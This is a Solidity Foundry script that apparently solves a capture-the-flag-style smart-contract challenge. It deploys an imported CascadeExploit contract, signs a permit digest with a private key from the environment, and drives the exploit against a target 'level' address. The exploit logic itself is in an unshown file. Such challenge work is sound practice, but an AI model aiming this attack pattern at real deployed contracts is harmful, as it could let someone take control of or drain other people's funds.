// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import {CascadeExploit, ILevel} from "../src/Solve.sol";

contract Solve is Script {
    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address levelAddr = vm.envAddress("CONTRACT_ADDRESS");
        ILevel level = ILevel(levelAddr);

        vm.startBroadcast(pk);

        CascadeExploit exploit = new CascadeExploit(levelAddr);
        uint256 deadline = block.timestamp + 1 days;
        uint256 salt = uint256(keccak256("cascade-salt"));
        bytes32 digest = exploit.permitDigest(deadline, salt);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);

        level.enroll();
        level.setActiveActor(address(exploit));
        exploit.execute(deadline, salt, v, r, s);

        vm.stopBroadcast();
    }
}
